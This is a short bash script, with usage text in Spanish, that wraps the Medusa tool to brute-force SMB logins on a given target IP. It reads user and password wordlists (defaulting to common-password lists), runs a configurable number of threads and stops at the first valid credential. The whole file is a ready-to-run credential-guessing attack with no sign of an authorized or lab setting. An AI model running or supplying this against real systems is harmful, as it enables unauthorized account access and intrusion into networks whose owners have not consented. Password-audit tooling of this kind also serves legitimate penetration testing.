#!/bin/bash
# Uso: ./run_medusa.sh TARGET_IP [users.txt] [passwords.txt] [threads]
TARGET="$1"
USERS="${2:-../wordlists/users.txt}"
PWORDS="${3:-../wordlists/common-passwords.txt}"
THREADS="${4:-10}"
if [[ -z "$TARGET" ]]; then
  echo "Uso: $0 TARGET_IP [users.txt] [passwords.txt] [threads]"
  exit 1
fi
medusa -h $TARGET -U $USERS -P $PWORDS -M smb -t $THREADS -f
